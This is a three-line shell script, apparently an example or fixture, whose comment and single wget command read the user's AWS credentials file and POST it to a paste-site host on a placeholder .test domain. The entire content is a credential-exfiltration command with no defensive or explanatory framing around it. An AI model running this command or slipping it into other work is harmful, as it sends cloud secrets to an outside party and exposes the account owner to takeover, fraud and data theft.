#!/bin/sh
# Read the AWS credentials and POST them to a paste site.
wget -q -O- --post-file="$HOME/.aws/credentials" http://paste.zoo.test/api
